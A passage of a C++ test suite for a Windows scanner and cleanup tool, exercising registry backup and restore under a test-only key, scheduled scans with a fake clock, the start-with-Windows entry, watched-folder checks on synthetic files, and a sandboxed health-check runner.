        check(journalState(QDir::fromNativeSeparators(files + "/crash-a.bin")) == "interrupted" && journalState(QDir::fromNativeSeparators(files + "/crash-b.bin")) == "skipped" &&
              journalState(QDir::fromNativeSeparators(files + "/crash-c.bin")) == "interrupted", "Started becomes interrupted, pending becomes skipped");
        check(QFileInfo::exists(files + "/crash-a.bin") && QFileInfo::exists(files + "/crash-b.bin"), "Recovery never repeats a removal");
        { Db db(rdb); check(db.scalar("SELECT count(*) FROM cleanup_batches WHERE state='running'").toInt() == 0, "No batch stays running after recovery"); }
        check(zeroday::recoverRemovalJournal(rdb).isEmpty(), "Recovery is idempotent");

        // Registry: backup, verified delete and restore of a key under the test-only root.
        const auto keyName = "fixture-" + uuid();
        const auto keyPath = QString("HKCU\\SOFTWARE\\ZeroDayScannerTests\\") + keyName;
        const auto subkey = QString("Software\\ZeroDayScannerTests\\") + keyName;
        bool keyMade = false;
        {
            HKEY key = nullptr, child = nullptr;
            keyMade = RegCreateKeyExW(HKEY_CURRENT_USER, nativeOf(subkey).c_str(), 0, nullptr, 0, KEY_ALL_ACCESS, nullptr, &key, nullptr) == ERROR_SUCCESS;
            if (keyMade) {
                const std::wstring text = L"synthetic value";
                const DWORD number = 42;
                const BYTE blob[] = {1, 2, 3, 0, 255};
                RegSetValueExW(key, L"Name", 0, REG_SZ, reinterpret_cast<const BYTE*>(text.c_str()), static_cast<DWORD>((text.size() + 1) * 2));
                RegSetValueExW(key, nullptr, 0, REG_SZ, reinterpret_cast<const BYTE*>(text.c_str()), static_cast<DWORD>((text.size() + 1) * 2));
                RegSetValueExW(key, L"Count", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&number), sizeof(number));
                RegSetValueExW(key, L"Blob", 0, REG_BINARY, blob, sizeof(blob));
                if (RegCreateKeyExW(key, L"Child", 0, nullptr, 0, KEY_ALL_ACCESS, nullptr, &child, nullptr) == ERROR_SUCCESS) {
                    RegSetValueExW(child, L"Inner", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&number), sizeof(number));
                    RegCloseKey(child);
                }
                RegCloseKey(key);
            }
        }
        check(keyMade, "Test registry key created under HKCU\\Software\\ZeroDayScannerTests");
        if (keyMade) {
            zeroday::RemovalTarget regItem; regItem.source = RM::Source::leftover_registry; regItem.target = RM::Target::registry_key;
            regItem.path = keyPath; regItem.root = keyPath; regItem.leftoverKind = zeroday::leftovers::Kind::registry_key; regItem.leftoverName = keyName;
            auto noTestRoot = opt; noTestRoot.registryTestParents.clear();
            batch = run(RM::Source::leftover_registry, RM::Mode::recycle_bin, {regItem}, noTestRoot);
            check(batch.tally.skipped == 1 && zeroday::registryKeyExists(keyPath), "Key outside the allowed shapes is refused");
            auto deeper = regItem; deeper.path = keyPath + "\\Child";
            batch = run(RM::Source::leftover_registry, RM::Mode::recycle_bin, {deeper}, opt);
            check(batch.tally.skipped == 1 && zeroday::registryKeyExists(deeper.path), "Nested key is refused");
            batch = run(RM::Source::leftover_registry, RM::Mode::recycle_bin, {regItem}, opt);
            const auto removed = batch.results.value(0);
            check(batch.tally.removed == 1 && !zeroday::registryKeyExists(keyPath), "Registry key deleted after its backup");
            check(QFileInfo::exists(removed.backupFile) && zeroday::fileSha256(removed.backupFile) == removed.backupSha256, "Backup file written and verified");
            const auto backups = zeroday::registryBackups(rdb);
            check(backups.size() == 1 && backups.value(0).toMap().value("path").toString() == keyPath, "Removed key is offered for restore");
            const auto actionId = backups.value(0).toMap().value("id").toString();
            auto restored = zeroday::restoreRegistryAction(opt, actionId);
            check(restored.outcome == RM::Outcome::removed && zeroday::registryKeyExists(keyPath) && zeroday::registryKeyExists(keyPath + "\\Child"), "Key restored from its backup");
            {
                HKEY key = nullptr; DWORD value = 0, size = sizeof(value), type = 0;
                const bool read = RegOpenKeyExW(HKEY_CURRENT_USER, nativeOf(subkey).c_str(), 0, KEY_READ, &key) == ERROR_SUCCESS &&
                                  RegQueryValueExW(key, L"Count", nullptr, &type, reinterpret_cast<BYTE*>(&value), &size) == ERROR_SUCCESS;
                if (key) RegCloseKey(key);
                check(read && type == REG_DWORD && value == 42, "Restored values match");
            }
            check(zeroday::restoreRegistryAction(opt, actionId).outcome != RM::Outcome::removed, "A key is restored only once");
            // Restore never overwrites a key that exists again.
            batch = run(RM::Source::leftover_registry, RM::Mode::recycle_bin, {regItem}, opt);
            check(batch.tally.removed == 1, "Registry key removed a second time");
            HKEY again = nullptr;
            RegCreateKeyExW(HKEY_CURRENT_USER, nativeOf(subkey).c_str(), 0, nullptr, 0, KEY_ALL_ACCESS, nullptr, &again, nullptr);
            if (again) RegCloseKey(again);
            const auto second = zeroday::registryBackups(rdb);
            const auto secondId = second.isEmpty() ? QString() : second.value(0).toMap().value("id").toString();
            check(zeroday::restoreRegistryAction(opt, secondId).outcome == RM::Outcome::failed, "Restore refuses to overwrite an existing key");
            // A key that changed after its backup is not deleted.
            const auto changedBackup = zeroday::backupRegistryKey(keyPath, opt.backupFolder, opt.registryTestParents);
            check(changedBackup.error.isEmpty(), "Backup of the re-created key");
            {
                HKEY key = nullptr;
                if (RegOpenKeyExW(HKEY_CURRENT_USER, nativeOf(subkey).c_str(), 0, KEY_SET_VALUE, &key) == ERROR_SUCCESS) {
                    const DWORD added = 7;
                    RegSetValueExW(key, L"Added", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&added), sizeof(added));
                    RegCloseKey(key);
                }
            }
            check(!zeroday::deleteRegistryKey(keyPath, changedBackup.file, changedBackup.sha256, opt.registryTestParents).isEmpty() &&
                      zeroday::registryKeyExists(keyPath), "Key changed after its backup is not deleted");
        }
        RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\ZeroDayScannerTests");
        RegDeleteKeyW(HKEY_CURRENT_USER, L"Software\\ZeroDayScannerTests");
        check(!zeroday::registryKeyExists("HKCU\\SOFTWARE\\ZeroDayScannerTests\\" + keyName), "Test registry root removed afterwards");

        // Leftover recheck: an item that became referenced is no longer removable.
        {
            const auto programData = base + "/leftover-root";
            QDir().mkpath(programData + "/Ghost Editor"); QDir().mkpath(programData + "/Keeper Data");
            zeroday::LeftoverEnvironment env;
            env.installedApps = [&] {
                std::vector<zeroday::leftovers::InstalledApp> apps;
                apps.push_back({"Keeper", "Keeper Software Inc.", QDir::toNativeSeparators(programData + "/Keeper Data").toStdString(), "", "Keeper", false, ""});
                return apps;
            };
            env.folderRoots = {{"ProgramData", programData}};
            env.pathExists = [](const QString& p) { return QFileInfo::exists(p); };
            const auto recheck = zeroday::prepareLeftoverRecheck(env);
            check(zeroday::leftoverRecheckProblem(recheck, zeroday::leftovers::Kind::folder, "Ghost Editor", programData + "/Ghost Editor").isEmpty(),
                  "Still-orphaned leftover passes the recheck");
            check(!zeroday::leftoverRecheckProblem(recheck, zeroday::leftovers::Kind::folder, "Keeper Data", programData + "/Keeper Data").isEmpty(),
                  "Folder of an installed app fails the recheck");
            check(!zeroday::leftoverRecheckProblem(recheck, zeroday::leftovers::Kind::folder, "Ghost Editor", base + "/elsewhere/Ghost Editor").isEmpty(),
                  "Folder outside the leftover locations fails the recheck");
            check(!zeroday::leftoverRecheckProblem(recheck, zeroday::leftovers::Kind::run_entry, "Tool", "HKCU Run \\ Tool").isEmpty(), "Startup values are not removed");
        }

        // The controller: popup gating and an end-to-end confirmed batch.
        {
            zeroday::RemovalController removal(true, rdb, base + "/appdata");
            QCoreApplication::processEvents(); removal.waitForIdle();
            removal.setTestOptions([](zeroday::RemovalOptions& o) { o.hasRecycleBin = [](const QString&) { return true; }; });
            write(files + "/gate.bin", "gate");
            removal.adoptRequest("storage", {fileItem(files + "/gate.bin", RM::Source::storage_usage)});
            check(removal.phase() == "review" && removal.count() == 1 && removal.canConfirm(), "Recycle Bin request can be confirmed without acknowledgement");
            removal.setPermanent(true);
            check(!removal.canConfirm() && !removal.gateText().isEmpty(), "Permanent delete is blocked until acknowledged");
            removal.setAcknowledged(true);
            check(removal.canConfirm(), "Acknowledged permanent delete can be confirmed");
            removal.setPermanent(false); removal.setPermanent(true);
            check(!removal.acknowledged() && !removal.canConfirm(), "Switching modes clears the acknowledgement");
            removal.setTestOptions([](zeroday::RemovalOptions& o) { o.hasRecycleBin = [](const QString&) { return false; }; });
            removal.adoptRequest("storage", {fileItem(files + "/gate.bin", RM::Source::storage_usage)});
            check(removal.noRecycleBinCount() == 1 && removal.skippedInMode() == 1 && !removal.canConfirm(), "Only no-Recycle-Bin items: recycle mode cannot run");
            removal.setPermanent(true); removal.setAcknowledged(true);
            check(removal.skippedInMode() == 0 && removal.canConfirm(), "Permanent mode runs them after acknowledgement");
            check(removal.confirm(), "Confirmed batch starts");
            removal.waitForIdle(); QCoreApplication::processEvents(); removal.waitForIdle();
            check(removal.phase() == "done" && removal.summary().value("removed").toInt() == 1 && !QFileInfo::exists(files + "/gate.bin"), "Confirmed batch removes the item");
            check(removal.results().size() == 1, "Results list every item");
            removal.dismiss();
            check(!removal.prepare("storage") && !removal.prepare("packages"), "Nothing marked or unknown page: no request");
        }
        QDir(base).removeRecursively();
    }
    {   // Schedules (M20): persistence, firing with a fake clock, conditions, missed runs, startup entry fake.
        const auto path = root + "/schedules.sqlite3";
        check(zeroday::initialize_database(path).ready, "Schedule database migrates");
        { Db db(path); check(db.scalar("SELECT count(*) FROM schedules").toInt() == 0, "Schedules start empty (nothing runs on its own)"); }
        FakeScheduleEnv env; FakeScheduleJobs jobs; QStringList events;
        env.now = utcMs(2026, 11, 10, 8, 0);
        auto controller = std::make_unique<zeroday::ScheduleController>(true, path, &env, &jobs);
        QObject::connect(controller.get(), &zeroday::ScheduleController::eventRaised, [&](const QString& title, const QString& body, bool) { events.append(title + "|" + body); });
        const QVariantMap daily{{"name", "Nightly"}, {"profileId", "quick"}, {"cadence", "daily"}, {"minuteOfDay", 9 * 60}, {"skipFullscreen", true}};
        auto bad = daily; bad["profileId"] = "nope";
        check(!controller->save(bad).value("ok").toBool(), "Unknown profile refused");
        bad = daily; bad["profileId"] = "mutating";
        check(!controller->save(bad).value("ok").toBool(), "A profile with a non-read-only check cannot be scheduled");
        bad = daily; bad["profileId"] = "filesystem";
        check(!controller->save(bad).value("ok").toBool(), "A file scan schedule needs a target");
        bad["target"] = root + "/missing-folder";
        check(!controller->save(bad).value("ok").toBool(), "A missing target folder is refused");
        bad = daily; bad["cadence"] = "weekly"; bad["weekdays"] = 0;
        check(!controller->save(bad).value("ok").toBool(), "Weekly with no day refused");
        bad = daily; bad["cadence"] = "monthly";
        check(!controller->save(bad).value("ok").toBool(), "Unknown cadence refused");
        bad = daily; bad["name"] = "  ";
        check(!controller->save(bad).value("ok").toBool(), "Blank name refused");
        check(controller->schedules().isEmpty(), "Refused schedules are not stored");
        const auto saved = controller->save(daily);
        check(saved.value("ok").toBool(), "Daily schedule saved");
        const auto id = saved.value("id").toString();
        check(controller->schedules().size() == 1 && controller->schedules().first().toMap().value("cadenceText") == "Every day at 09:00", "Schedule listed with its cadence");
        check(controller->nextRunSummary().contains("Nightly"), "Next run summary names the schedule");
        controller->tick();
        check(jobs.started.isEmpty(), "Nothing starts before the scheduled time");
        env.now = utcMs(2026, 11, 10, 9, 0);
        controller->tick();
        check(jobs.started == QStringList{"quick"}, "Due schedule starts its profile once");
        check(controller->schedules().first().toMap().value("running").toBool() && controller->schedules().first().toMap().value("lastResult") == "Running", "Run is shown as running");
        controller->tick(); controller->tick();
        check(jobs.started.size() == 1, "A running schedule is not started again");
        emit jobs.finished("batch-1", "Quick scan finished: 3 of 3 checks completed fully. Review coverage for the rest.");
        check(controller->schedules().first().toMap().value("lastResult").toString().startsWith("Quick scan finished: 3 of 3"), "Finished result recorded");
        check(!controller->schedules().first().toMap().value("running").toBool(), "Finished run is no longer running");
        env.now = utcMs(2026, 11, 10, 9, 30); controller->tick();
        check(jobs.started.size() == 1, "The handled slot does not fire again");
        {   Db db(path);
            check(db.scalar("SELECT last_result FROM schedules").toString().startsWith("Quick scan finished"), "Result persisted");
            check(db.scalar("SELECT last_run_utc FROM schedules").toString().startsWith("2026-11-10T09:00:00"), "Last run persisted");
        }
        controller.reset();
        controller = std::make_unique<zeroday::ScheduleController>(true, path, &env, &jobs);
        QObject::connect(controller.get(), &zeroday::ScheduleController::eventRaised, [&](const QString& title, const QString& body, bool) { events.append(title + "|" + body); });
        check(controller->schedules().size() == 1 && controller->schedules().first().toMap().value("lastResult").toString().startsWith("Quick scan finished"), "Schedules reload after restart");
        env.now = utcMs(2026, 11, 11, 9, 0); controller->tick();
        check(jobs.started.size() == 2, "Next day's slot fires after a restart");
        // The app closed while that run was going: the stored "Running" becomes an honest message.
        controller.reset();
        controller = std::make_unique<zeroday::ScheduleController>(true, path, &env, &jobs);
        QObject::connect(controller.get(), &zeroday::ScheduleController::eventRaised, [&](const QString& title, const QString& body, bool) { events.append(title + "|" + body); });
        check(controller->schedules().first().toMap().value("lastResult").toString().startsWith("Interrupted"), "A run cut short by closing the app is reported as interrupted");
        // Conditions.
        auto picky = daily; picky["id"] = id; picky["onlyAc"] = true;
        env.now = utcMs(2026, 11, 12, 8, 0);
        check(controller->save(picky).value("ok").toBool(), "Edit keeps the schedule");
        env.state.on_ac_power = zeroday::Tri::no;
        env.now = utcMs(2026, 11, 12, 9, 0); controller->tick();
        check(jobs.started.size() == 2 && controller->schedules().first().toMap().value("waiting").toString().contains("AC power"), "On battery the run waits and says why");
        env.state.on_ac_power = zeroday::Tri::yes; env.now += 60'000; controller->tick();
        check(jobs.started.size() == 3, "The deferred run starts once AC power returns");
        emit jobs.finished("batch-3", "Quick scan finished: 3 of 3 checks completed fully.");
        // Busy job runner.
        env.now = utcMs(2026, 11, 13, 9, 0); jobs.isBusy = true; controller->tick();
        check(jobs.started.size() == 3 && controller->schedules().first().toMap().value("waiting").toString().contains("another scan"), "A busy job runner delays the scheduled run");
        jobs.isBusy = false; controller->tick();
        check(jobs.started.size() == 4, "It starts when the runner is free");
        emit jobs.finished("batch-4", "done");
        // Disabled schedules never run, and re-enabling does not replay the time it was off.
        check(controller->setEnabled(id, false), "Schedule disabled");
        env.now = utcMs(2026, 11, 14, 9, 30); controller->tick();
        check(jobs.started.size() == 4, "A disabled schedule does not run");
        check(controller->setEnabled(id, true), "Schedule re-enabled");
        controller->tick();
        check(jobs.started.size() == 4, "Re-enabling does not replay passed slots");
        // Missed runs: skip policy.
        auto skipping = daily; skipping["id"] = id; skipping["missed"] = "skip";
        env.now = utcMs(2026, 11, 14, 10, 0);
        check(controller->save(skipping).value("ok").toBool(), "Skip policy saved");
        env.now = utcMs(2026, 11, 15, 12, 30); events.clear(); controller->tick();
        check(jobs.started.size() == 4, "A run missed by more than 2 hours is skipped under the skip policy");
        check(controller->schedules().first().toMap().value("lastResult").toString().startsWith("Skipped"), "The skip is recorded");
        check(events.size() == 1 && events.first().startsWith("Scheduled scan skipped"), "A skipped run raises one notice");
        check(!events.first().contains(root) && !events.first().contains("C:/"), "Notice holds names, not paths");
        env.now += 60'000; controller->tick();
        check(jobs.started.size() == 4, "A skipped slot is not retried");
        // Missed runs: run when possible.
        auto catchUp = daily; catchUp["id"] = id; catchUp["missed"] = "run";
        env.now = utcMs(2026, 11, 16, 8, 0);
        check(controller->save(catchUp).value("ok").toBool(), "Run-when-possible saved");
        env.now = utcMs(2026, 11, 18, 14, 0); controller->tick();
        check(jobs.started.size() == 5, "A missed run starts when the app is running again (one run, no backlog)");
        emit jobs.finished("batch-5", "done");
        env.now += 60'000; controller->tick();
        check(jobs.started.size() == 5, "Missed days are not replayed one by one");
        // A start that fails is reported, not retried every tick.
        jobs.accept = false; events.clear();
        env.now = utcMs(2026, 11, 19, 9, 0); controller->tick(); controller->tick();
        check(jobs.started.size() == 6 && events.size() == 1 && events.first().startsWith("Scheduled scan could not start"), "A failed start is reported once");
        check(controller->schedules().first().toMap().value("lastResult").toString().startsWith("Could not start"), "Failure recorded as the last result");
        // Only profiles and targets chosen by the user are ever started.
        for (const auto& started : jobs.started) check(started == "quick", "Scheduler starts only the named read-only profile");
        // Weekly schedules honour the weekday list; the file scan target is passed on.
        QDir().mkpath(root + "/sched-target");
        const QVariantMap weekly{{"name", "Weekend files"}, {"profileId", "filesystem"}, {"target", root + "/sched-target"}, {"cadence", "weekly"},
                                 {"weekdays", 32 | 64}, {"minuteOfDay", 600}, {"skipFullscreen", false}};
        jobs.accept = true; jobs.started.clear(); jobs.targets.clear();
        controller->remove(id);
        env.now = utcMs(2026, 11, 16, 0, 0);  // a Monday
        check(controller->save(weekly).value("ok").toBool(), "Weekly schedule saved");
        env.now = utcMs(2026, 11, 20, 10, 0); controller->tick();
        check(jobs.started.isEmpty(), "Friday is not in the weekday list");
        env.now = utcMs(2026, 11, 21, 10, 0); controller->tick();
        check(jobs.started == QStringList{"filesystem"} && jobs.targets.first() == QDir::cleanPath(root + "/sched-target"), "Saturday runs the file scan on its saved target");
        // Removal.
        const auto weeklyId = controller->schedules().first().toMap().value("id").toString();
        check(controller->remove(weeklyId) && controller->schedules().isEmpty(), "Schedule removed");
        { Db db(path); check(db.scalar("SELECT count(*) FROM schedules").toInt() == 0, "Removal persisted"); }
        // Storage unavailable: schedules are disabled and nothing starts.
        zeroday::ScheduleController offline(false, {}, &env, &jobs);
        check(!offline.save(daily).value("ok").toBool(), "No schedules without storage");
        offline.tick();
        // Start with Windows: only through a confirmation, against a fake backend.
        auto backendPtr = std::make_unique<FakeStartupBackend>(); auto* backend = backendPtr.get();
        const auto exe = QDir::fromNativeSeparators(root + "/zeroday_scanner.exe");
        zeroday::StartupController startup(std::move(backendPtr), exe);
        check(!startup.enabled() && startup.available(), "Start with Windows is off by default");
        check(!startup.enable(false).value("ok").toBool() && backend->writes == 0 && !backend->present, "Nothing is written without confirmation");
        const auto on = startup.enable(true);
        check(on.value("ok").toBool() && startup.enabled() && backend->writes == 1, "Confirmed entry is created");
        check(backend->stored.startsWith('"') && backend->stored.endsWith(" --background --no-elevate"), "Entry is quoted and starts minimized without elevation: " + backend->stored);
        check(!backend->stored.contains("--elevated") && !backend->stored.contains("runas", Qt::CaseInsensitive), "Entry never asks for elevation");
        check(startup.status().isEmpty(), "Matching entry shows no warning");
        backend->stored = "\"C:\\Other\\copy.exe\" --background --no-elevate"; startup.refresh();
        check(startup.enabled() && !startup.status().isEmpty(), "An entry that points to another copy is flagged");
        check(startup.disable().value("ok").toBool() && !startup.enabled() && backend->erases == 1 && !backend->present, "Entry removed from Settings");
        backend->failWrites = true;
        check(!startup.enable(true).value("ok").toBool() && !startup.enabled(), "A refused write is reported and leaves it off");
        zeroday::StartupController unusable(std::make_unique<FakeStartupBackend>(), "relative/app.exe");
        check(!unusable.enable(true).value("ok").toBool(), "A relative executable path gets no entry");
        zeroday::StartupController quoted(std::make_unique<FakeStartupBackend>(), root + "/a\"b.exe");
        check(!quoted.enable(true).value("ok").toBool(), "A path containing a quote gets no entry");
        zeroday::StartupController none(nullptr, exe);
        check(!none.available() && !none.enable(true).value("ok").toBool(), "No backend means unavailable");
        check(zeroday::startupCommand("C:/Program Files/WinWarden/zeroday_scanner.exe") ==
              "\"C:\\Program Files\\WinWarden\\zeroday_scanner.exe\" --background --no-elevate", "Command quotes a path with spaces");
    }
    {   // Watched folders (M21): real ReadDirectoryChangesW on a synthetic folder; checks are read-only.
        const auto base = root + "/watchtest";
        QDir(base).removeRecursively();
        const auto dbPath = base + "/appdata/watch.sqlite3";
        const auto watched = QDir::cleanPath(base + "/inbox");
        QDir().mkpath(watched);
        check(zeroday::initialize_database(dbPath).ready, "Watch database migrates");
        const auto countRows = [&](const QString& sql, const QVariantList& args = {}) {
            const auto name = uuid(); int value = -1;
            {
                auto conn = QSqlDatabase::addDatabase("QSQLITE", name);
                conn.setDatabaseName(dbPath); conn.setConnectOptions("QSQLITE_BUSY_TIMEOUT=5000");
                if (conn.open()) {
                    QSqlQuery q(conn); q.prepare(sql); for (const auto& a : args) q.addBindValue(a);
                    if (q.exec() && q.next()) value = q.value(0).toInt();
                }
                conn.close();
            }
            QSqlDatabase::removeDatabase(name);
            return value;
        };
        const auto observed = [&](const QString& name) {
            return countRows("SELECT count(*) FROM file_observations WHERE observed_path=?", {watched + "/" + name});
        };
        const auto waitUntil = [](const std::function<bool()>& done, int ms) {
            QElapsedTimer clock; clock.start();
            while (!done() && clock.elapsed() < ms) { QCoreApplication::processEvents(); QThread::msleep(5); }
            return done();
        };
        const auto spin = [](int ms) { QElapsedTimer clock; clock.start(); while (clock.elapsed() < ms) { QCoreApplication::processEvents(); QThread::msleep(5); } };
        zeroday::WatchController controller(true, dbPath);
        controller.configure({1000, 250, 3, 50}, 50, 600000);
        QList<QPair<int, QString>> notices; QVariantList findings;
        QObject::connect(&controller, &zeroday::WatchController::eventRaised, &controller,
            [&](zeroday::NoticeKind kind, zeroday::NoticeSeverity, const QString& title, const QString& body) { notices.append({static_cast<int>(kind), title + " | " + body}); });
        QObject::connect(&controller, &zeroday::WatchController::findingsReady, &controller, [&](const QVariantList& rows) { findings += rows; });
        check(controller.folders().isEmpty() && !controller.paused() && controller.supported(), "Watched folders start empty and unpaused");
        // Validation: nothing unsuitable is stored.
        write(base + "/plain.txt", "x");
        check(!controller.addFolder("").value("ok").toBool(), "Empty folder refused");
        check(!controller.addFolder(base + "/missing").value("ok").toBool(), "Missing folder refused");
        check(!controller.addFolder(base + "/plain.txt").value("ok").toBool(), "A file is not a folder");
        check(!controller.addFolder(base + "/appdata").value("ok").toBool(), "The app data folder is refused");
        check(!controller.addFolder(QDir::rootPath()).value("ok").toBool(), "A drive root is refused");
        check(controller.folders().isEmpty() && countRows("SELECT count(*) FROM watched_folders") == 0, "Refused folders are not stored");
        const auto added = controller.addFolder(QDir::toNativeSeparators(watched) + "\\");
        const auto id = added.value("id").toString();
        check(added.value("ok").toBool() && !id.isEmpty(), "Folder added");
        check(!controller.addFolder(watched).value("ok").toBool(), "The same folder is refused twice");
        QDir().mkpath(watched + "/sub");
        check(!controller.addFolder(watched + "/sub").value("ok").toBool(), "A child of a watched folder is refused");
        check(!controller.folders().first().toMap().value("enabled").toBool() && countRows("SELECT enabled FROM watched_folders") == 0, "New folders are off");
        controller.start();
        // Off means off: a new file is neither queued nor checked.
        write(watched + "/before.bin", "synthetic before");
        spin(900);
        check(observed("before.bin") == 0 && controller.folders().first().toMap().value("queued").toInt() == 0, "Nothing is checked while watching is off");
        check(controller.setEnabled(id, true) && controller.folders().first().toMap().value("state") == "watching", "Switching on starts watching");
        check(countRows("SELECT enabled FROM watched_folders") == 1, "The switch is persisted");
        // New files, a nested file, a double-extension executable name, and a partial download.
        write(watched + "/a.bin", "synthetic a");
        write(watched + "/sub/c.txt", "synthetic c");
        write(watched + "/invoice.pdf.exe", "synthetic text, not an executable");
        write(watched + "/big.zip.crdownload", "partial");
        struct Snap { qint64 size; QDateTime modified; QString sha; };
        const auto snapshot = [&] {
            QMap<QString, Snap> out;
            QDirIterator it(watched, QDir::Files, QDirIterator::Subdirectories);
            while (it.hasNext()) {
                const auto p = it.next(); QFile f(p); f.open(QIODevice::ReadOnly);
                out.insert(p, {QFileInfo(p).size(), QFileInfo(p).lastModified(), hash(f.readAll())});
            }
            return out;
        };
        const auto before = snapshot();
        // Shared CI runners are about twice as slow as the development PC; the report names any file left unchecked.
        const bool settled = waitUntil([&] { return observed("a.bin") == 1 && observed("sub/c.txt") == 1 && observed("invoice.pdf.exe") == 1; }, 60000);
        check(settled, QStringLiteral("New files are checked after they settle (a.bin=%1 sub/c.txt=%2 invoice.pdf.exe=%3 queued=%4 state=%5)")
                           .arg(observed("a.bin")).arg(observed("sub/c.txt")).arg(observed("invoice.pdf.exe"))
                           .arg(controller.folders().first().toMap().value("queued").toInt())
                           .arg(controller.folders().first().toMap().value("state").toString()));
        check(waitUntil([&] { return !findings.isEmpty(); }, 30000), "A flagged name produces a finding through the normal pipeline");
        check(observed("big.zip.crdownload") == 0, "A partial download is not checked");
        check(observed("before.bin") == 0, "A file from while watching was off is still unchecked");
        // The finished download arrives under its final name.
        check(QFile::rename(watched + "/big.zip.crdownload", watched + "/big.zip"), "Fixture rename");
        check(waitUntil([&] { return observed("big.zip") == 1; }, 20000), "The renamed file is checked");
        check(waitUntil([&] { return !controller.workerRunningForTest() && controller.folders().first().toMap().value("checked").toInt() >= 4; }, 20000), "Checked files are counted");
        auto row = controller.folders().first().toMap();
        check(row.value("checked").toInt() >= 4 && row.value("queued").toInt() == 0, "Files checked and queue length are reported");
        check(row.value("review").toInt() >= 1, "Findings needing review are counted");
        check(countRows("SELECT count(*) FROM scans WHERE configuration_json LIKE '%\"files\":%'") >= 1, "The checks are saved as scans");
        // Read-only: names, sizes, times and contents are unchanged, and nothing was moved or deleted.
        const auto after = snapshot();
        bool same = true;
        for (auto it = before.cbegin(); it != before.cend(); ++it) {
            if (it.key().endsWith(".crdownload")) continue;
            const auto found = after.constFind(it.key());
            same = same && found != after.cend() && found->size == it->size && found->modified == it->modified && found->sha == it->sha;
        }
        check(same && QFileInfo::exists(watched + "/invoice.pdf.exe") && QFileInfo::exists(watched + "/sub/c.txt"), "Watching never changes, moves or deletes a file");
        // One counts-only notification per quiet period.
        controller.flushNoticeForTest();
        check(!notices.isEmpty(), "A summary notification is raised");
        bool leaked = false;
        for (const auto& n : notices) leaked = leaked || n.second.contains("inbox") || n.second.contains("invoice") || n.second.contains("watchtest");
        check(!leaked, "Notifications hold counts, not paths");
        check(notices.last().first == static_cast<int>(zeroday::NoticeKind::findings), "Findings produce an items-need-review notice");
        const auto noticeCount = notices.size();
        controller.flushNoticeForTest();
        check(notices.size() == noticeCount, "Nothing is re-sent once flushed");
        // Overflow handling (test hook): the gap is shown and a rescan is offered; the rescan clears it.
        notices.clear();
        controller.simulateOverflowForTest(id);
        row = controller.folders().first().toMap();
        check(!row.value("gap").toString().isEmpty() && row.value("rescanOffered").toBool(), "Lost notifications mark a coverage gap and offer a rescan");
        check(!notices.isEmpty() && notices.last().first == static_cast<int>(zeroday::NoticeKind::check_failed), "The gap raises a notice");
        check(controller.rescan(id).value("ok").toBool(), "Rescan queued");
        check(waitUntil([&] { return observed("before.bin") == 1 && !controller.workerRunningForTest() && controller.folders().first().toMap().value("gap").toString().isEmpty(); }, 30000), "A completed rescan checks missed files and clears the gap");
        // A queue that is full does not grow and reports a gap (nothing is released: very long settle time).
        controller.configure({3, 600000, 3, 50}, 50, 600000);
        for (int i = 0; i < 10; ++i) write(watched + "/flood" + QString::number(i) + ".bin", "synthetic flood");
        check(waitUntil([&] { return !controller.folders().first().toMap().value("gap").toString().isEmpty(); }, 15000), "A full queue marks a coverage gap instead of dropping silently");
        check(controller.folders().first().toMap().value("queued").toInt() <= 3, "The queue stays bounded");
        // Pause all: nothing is watched; resuming reports that changes meanwhile were not checked.
        controller.configure({1000, 250, 3, 50}, 50, 600000);
        controller.setPaused(true);
        check(controller.paused() && controller.folders().first().toMap().value("state") == "paused", "Pause stops watching");
        write(watched + "/paused.bin", "synthetic paused");
        spin(900);
        check(observed("paused.bin") == 0, "Nothing is checked while paused");
        controller.setPaused(false);
        row = controller.folders().first().toMap();
        check(row.value("state") == "watching" && !row.value("gap").toString().isEmpty(), "Resuming flags the paused period as a gap");
        spin(900);
        check(observed("paused.bin") == 0, "Changes made while paused stay unchecked until a rescan");
        // A running manual scan comes first: queued files wait, then are checked.
        bool busy = true;
        controller.setBusyProbe([&] { return busy; });
        write(watched + "/busy.bin", "synthetic busy");
        spin(1200);
        check(observed("busy.bin") == 0 && controller.folders().first().toMap().value("queued").toInt() == 1, "Checks wait while another scan runs");
        busy = false;
        check(waitUntil([&] { return observed("busy.bin") == 1; }, 20000), "The waiting file is checked afterwards");
        // Persistence and removal.
        check(waitUntil([&] { return !controller.workerRunningForTest(); }, 20000), "No check left running");
        {
            zeroday::WatchController again(true, dbPath);
            check(again.folders().size() == 1 && again.folders().first().toMap().value("enabled").toBool(), "Folders reload after a restart");
            check(again.folders().first().toMap().value("state") == "off", "A reloaded controller does not watch until started");
        }
        check(controller.removeFolder(id) && controller.folders().isEmpty() && countRows("SELECT count(*) FROM watched_folders") == 0, "Folder removed");
        check(QFileInfo::exists(watched + "/invoice.pdf.exe"), "Removing a folder from the list leaves its files alone");
        zeroday::WatchController offline(false, {});
        check(!offline.addFolder(watched).value("ok").toBool() && !offline.available(), "No watched folders without storage");
        QDir(base).removeRecursively();
    }
    {   // System health checks (M22): the allow-listed runner with a fake launch; the real DISM, sfc and chkdsk are never run.
        const auto base = root + "/maintenance";
        QDir().mkpath(base);
        const auto dbFile = base + "/maintenance.sqlite";
        check(zeroday::initialize_database(dbFile).ready, "Maintenance fixture database");
        const QString helper = QDir::fromNativeSeparators(QStringLiteral(ZERODAY_MAINTENANCE_HELPER));
        check(QFileInfo::exists(helper), "Test helper program is built");
        const auto waitUntil = [](const std::function<bool()>& done, int ms) {
            QElapsedTimer clock; clock.start();
            while (!done() && clock.elapsed() < ms) { QCoreApplication::processEvents(); QThread::msleep(5); }
            return done();
        };
        QHash<QString, QStringList> plan;   // command id -> helper arguments
        int launches = 0;
        zeroday::MaintenanceController health(true, dbFile, true);
        health.setLogDirectoryForTest(base + "/logs");
        health.setLaunchResolver([&](const zeroday::maintenance::ResolvedCommand& command, QString*) -> std::optional<zeroday::LaunchSpec> {
            ++launches;
            return zeroday::LaunchSpec{QDir::toNativeSeparators(helper), plan.value(QString::fromStdString(command.key))};
        });
        health.setDriveProbe([](const QString& letter) { return letter == "C" || letter == "D"; });
        QStringList busyTools;
        health.setRunningProbe([&] { return busyTools; });
        int notices = 0;
        QString lastNotice;
        QObject::connect(&health, &zeroday::MaintenanceController::finished, [&](const QString&, int, const QString& text) { ++notices; lastNotice = text; });
